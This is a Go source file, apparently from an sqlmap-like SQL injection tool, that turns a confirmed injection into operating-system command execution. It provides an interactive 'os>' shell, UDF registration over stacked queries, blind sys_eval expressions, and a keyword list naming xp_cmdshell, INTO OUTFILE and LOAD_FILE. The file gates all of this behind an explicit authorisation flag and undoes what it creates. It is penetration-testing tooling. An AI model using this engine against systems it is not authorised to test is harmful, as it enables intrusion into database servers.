// Package osx plans and drives command execution against a confirmed injection.
//
// Scope and safety model — read this before changing anything here:
//
//   - Nothing in this package runs unless the user passed --os-cmd or --os-shell
//     *and* acknowledged the escalation (interactive prompt, or
//     --i-am-authorized for unattended runs). The kernel refuses to emit SQL
//     without that flag; this package refuses to even build a plan.
//   - Every artefact the plan creates (UDF, plugin, staging table, stored
//     function, config change, written file) carries an undo statement.
//     Cleanup runs in reverse order and is attempted even when a step fails or
//     the context is cancelled.
//   - Only documented primitives are used, and dialects without one are
//     reported as unsupported instead of faked.
package osx

import (
	"context"
	"errors"
	"fmt"
	"io"
	"strings"
	"time"

	"github.com/xqlmap/xqlmap/internal/cli"
	"github.com/xqlmap/xqlmap/internal/detect"
	"github.com/xqlmap/xqlmap/internal/httpx"
	"github.com/xqlmap/xqlmap/internal/kernel"
	"github.com/xqlmap/xqlmap/internal/logx"
	"github.com/xqlmap/xqlmap/internal/shell"
	"github.com/xqlmap/xqlmap/internal/target"
)

// Runner executes a statement and returns its textual result.
type Runner func(ctx context.Context, stmt string) (string, error)

// Engine binds a plan to a transport.
type Engine struct {
	Log    *logx.Logger
	Opts   *cli.Options
	Target *target.Target
	DBMS   string
	Out    io.Writer

	// Transport is the channel the plan was validated against: "blind" (expression
	// oracle), "stacked" (stitched statements) or "direct" (statement API).
	Transport string

	// Run is supplied by the transport.
	Run Runner
}

// New builds the engine and refuses early when the mode was not authorised.
func New(l *logx.Logger, o *cli.Options, t *target.Target, f detect.Finding, out io.Writer) (*Engine, error) {
	if o.OSCmd == "" && !o.OSShell {
		return nil, errors.New("command execution was not requested (--os-cmd / --os-shell)")
	}
	if !o.Authorized {
		return nil, errors.New("command execution requires explicit authorisation: " +
			"re-run with --i-am-authorized or answer the interactive prompt")
	}
	dbms := f.DBMS
	if o.DBMS != "" {
		dbms = o.DBMS
	}
	if dbms == "" {
		// Guessing MySQL here sends MySQL DDL at an unknown server.
		return nil, errors.New("command execution needs a known DBMS (fingerprinting found none; use --dbms)")
	}
	return &Engine{Log: l, Opts: o, Target: t, DBMS: dbms, Out: out}, nil
}

// Plan builds and reports the plan without applying it, narrowed to what the
// selected transport can actually do.
func (e *Engine) Plan() (*kernel.OsPlan, string, error) {
	ch := e.Opts.OSChannel
	if ch == "" {
		ch = "dbms"
	}
	plan, render, _, err := kernel.OsPlanFor(e.DBMS, e.Opts.Authorized, ch, e.Opts.OSPath)
	if err != nil {
		return nil, "", err
	}
	if e.Transport == "blind" && ch != "web" {
		plan, render = narrowToExpression(plan)
	}
	return plan, render, nil
}

// Apply runs the plan's steps, collecting the ones that succeeded so they can be
// undone. A failing non-probe step aborts the rest and triggers cleanup.
func (e *Engine) Apply(ctx context.Context, plan *kernel.OsPlan) (applied []kernel.OsStep, err error) {
	if plan == nil {
		return nil, errors.New("no execution plan (kernel unavailable or plan not built)")
	}
	if e.Run == nil {
		return nil, errors.New("no statement runner configured")
	}
	if plan.Unsupported != nil {
		return nil, errors.New(*plan.Unsupported)
	}
	for _, st := range plan.Steps {
		out, runErr := e.Run(ctx, st.SQL)
		if runErr != nil {
			if st.Probe {
				e.Log.Debugf("probe failed (not fatal): %s: %v", st.Intent, runErr)
				continue
			}
			// A client-side error (timeout, reset) does not prove the step
			// did not run server-side. Queue its undo anyway; undo
			// statements are idempotent by construction.
			if st.Undo != nil && strings.TrimSpace(*st.Undo) != "" {
				applied = append(applied, st)
			}
			return applied, fmt.Errorf("step %q failed: %w", st.Intent, runErr)
		}
		applied = append(applied, st)
		if st.Probe {
			e.Log.Debugf("probe ok: %s -> %s", st.Intent, clip(out, 200))
			continue
		}
		e.Log.Infof("applied: %s", st.Intent)
	}
	return applied, nil
}

// Cleanup undoes whatever was applied, newest first. It is deliberately tolerant:
// a failure to undo one step must not stop the rest.
func (e *Engine) Cleanup(ctx context.Context, applied []kernel.OsStep) []error {
	if e.Run == nil {
		if len(applied) > 0 {
			return []error{errors.New("no statement runner configured for cleanup")}
		}
		return nil
	}
	// Cleanup must survive the cancellation that triggered it (Ctrl+C, API
	// stop): undoing artefacts is exactly the work that cannot be skipped.
	ctx, cancel := context.WithTimeout(context.WithoutCancel(ctx), 2*time.Minute)
	defer cancel()
	var errs []error
	for i := len(applied) - 1; i >= 0; i-- {
		st := applied[i]
		if st.Undo == nil || strings.TrimSpace(*st.Undo) == "" {
			continue
		}
		if _, err := e.Run(ctx, *st.Undo); err != nil {
			errs = append(errs, fmt.Errorf("undo %q: %w", st.Intent, err))
			e.Log.Warnf("cleanup failed for %q: %v", st.Intent, err)
			continue
		}
		e.Log.Infof("cleaned up: %s", st.Intent)
	}
	return errs
}

// NeedsWrites reports whether a plan has to change target state. Only a
// transport that can run stacked DDL may do that.
func NeedsWrites(p *kernel.OsPlan) bool {
	if p == nil {
		return false
	}
	for _, st := range p.Steps {
		if st.Probe {
			continue
		}
		up := strings.Join(strings.Fields(strings.ToUpper(st.SQL)), " ")
		for _, kw := range []string{"CREATE ", "DROP ", "INSERT ", "UPDATE ", "DELETE ",
			"ALTER ", "GRANT ", "REVOKE ", "TRUNCATE ", " INTO DUMPFILE", " INTO OUTFILE",
			"SP_CONFIGURE", "XP_CMDSHELL", "LOAD_FILE", "INTO @", "SET GLOBAL", "SET @@GLOBAL"} {
			if strings.HasPrefix(up, kw) || strings.Contains(up, " "+kw) || strings.Contains(up, kw) {
				return true
			}
		}
	}
	return false
}

// SelectTransport picks the strongest transport available for this finding and
// says whether it can run DDL. A boolean-blind-only injection is enough to
// *execute* (the command is evaluated inside an expression), but not to register
// a UDF, so the plan is narrowed instead of silently failing every write step.
// SelectTransportFor bases the transport on the technique detection actually
// proved, not on the --technique flag (whose default BEUSTQ contains S and
// used to claim stacked/DDL capability on a boolean-only finding).
func SelectTransportFor(findingTechnique string) (string, bool) {
	if strings.Contains(strings.ToLower(findingTechnique), "stacked") {
		return "stacked", true
	}
	return "blind", false
}

// Command runs one command through the plan's exec template.
func (e *Engine) Command(ctx context.Context, plan *kernel.OsPlan, cmd string) (string, error) {
	if plan == nil || e.Run == nil {
		return "", errors.New("no execution plan or runner configured")
	}
	if plan.ExecTemplate == nil {
		return "", errors.New("this plan has no execution template")
	}
	stmt := strings.ReplaceAll(*plan.ExecTemplate, "{cmd}", escapeSQL(cmd))
	return e.Run(ctx, stmt)
}

// escapeSQL quotes a value for a single-quoted SQL literal.
func escapeSQL(s string) string { return strings.ReplaceAll(s, "'", "''") }

// Shell is a small REPL over Command.
func (e *Engine) Shell(ctx context.Context, plan *kernel.OsPlan, in io.Reader) error {
	return shell.RunLines(in, e.Out, "os> ", `type \q to leave · commands run as the DBMS service account`,
		func(line string) bool {
			res, err := e.Command(ctx, plan, line)
			if err != nil {
				fmt.Fprintf(e.Out, "error: %v\n", err)
				return true
			}
			fmt.Fprint(e.Out, strings.TrimRight(res, "\n"))
			fmt.Fprintln(e.Out)
			return true
		})
}

// narrowToExpression strips the steps an expression-only channel cannot run
// (DDL, file writes, config changes) and keeps the ones that only *read* or that
// evaluate the command itself. The result is a truthful plan for that channel,
// not a plan that half-fails.
func narrowToExpression(p *kernel.OsPlan) (*kernel.OsPlan, string) {
	out := *p
	out.Steps = nil
	for _, st := range p.Steps {
		if st.Undo == nil || st.Probe {
			out.Steps = append(out.Steps, st)
			continue
		}
		up := strings.ToUpper(st.SQL)
		if strings.HasPrefix(up, "CREATE") || strings.HasPrefix(up, "DROP") ||
			strings.Contains(up, " INTO DUMPFILE") || strings.Contains(up, " INTO OUTFILE") ||
			strings.Contains(up, "SP_CONFIGURE") {
			continue
		}
		out.Steps = append(out.Steps, st)
	}
	out.Caveats = append(out.Caveats,
		"expression-only channel: no UDF/function registration was attempted, so the "+
			"command runs with whatever primitive the target already exposes")
	return &out, kernel.RenderOsPlan(&out)
}

// Runner builds the transport for a plan.
func NewRunner(transport string, l *logx.Logger, h *httpx.Client, o *cli.Options,
	t *target.Target, f detect.Finding, plan *kernel.OsPlan) (Runner, error) {
	switch transport {
	case "stacked":
		return StackedRunner(l, h, o, t, f, plan)
	case "blind", "":
		sh, err := shell.New(l, h, o, t, f, io.Discard)
		if err != nil {
			return nil, err
		}
		if plan != nil && plan.Readback != nil {
			// a stitched channel is available: allow writes, keep read-only otherwise
			sh.WriteMode = true
		}
		return func(ctx context.Context, stmt string) (string, error) {
			return sh.Query(ctx, stmt)
		}, nil
	default:
		return nil, fmt.Errorf("transport %q is not implemented", transport)
	}
}

// StackedRunner runs DDL and reads the result back through the page, using the
// kernel's markers. This is the channel that can register a UDF.
func StackedRunner(l *logx.Logger, h *httpx.Client, o *cli.Options, t *target.Target,
	f detect.Finding, plan *kernel.OsPlan) (Runner, error) {
	sh, err := shell.New(l, h, o, t, f, io.Discard)
	if err != nil {
		return nil, err
	}
	return func(ctx context.Context, stmt string) (string, error) {
		return sh.StackTrace(ctx, stmt, plan)
	}, nil
}

// BlindRunner answers statements through the boolean-oracle SQL shell.
//
// That transport can only evaluate an *expression*, so it can read (`SELECT
// sys_eval('id')`) but cannot execute DDL. A plan applied over it must therefore
// have no write steps — see SelectTransport.
func BlindRunner(l *logx.Logger, h *httpx.Client, o *cli.Options, t *target.Target, f detect.Finding) (Runner, string, error) {
	sh, err := shell.New(l, h, o, t, f, io.Discard)
	if err != nil {
		return nil, "", err
	}
	return func(ctx context.Context, stmt string) (string, error) {
		return sh.Query(ctx, stmt)
	}, "blind", nil
}

func clip(s string, n int) string {
	s = strings.ReplaceAll(s, "\n", " ")
	if len(s) <= n {
		return s
	}
	return s[:n] + "…"
}
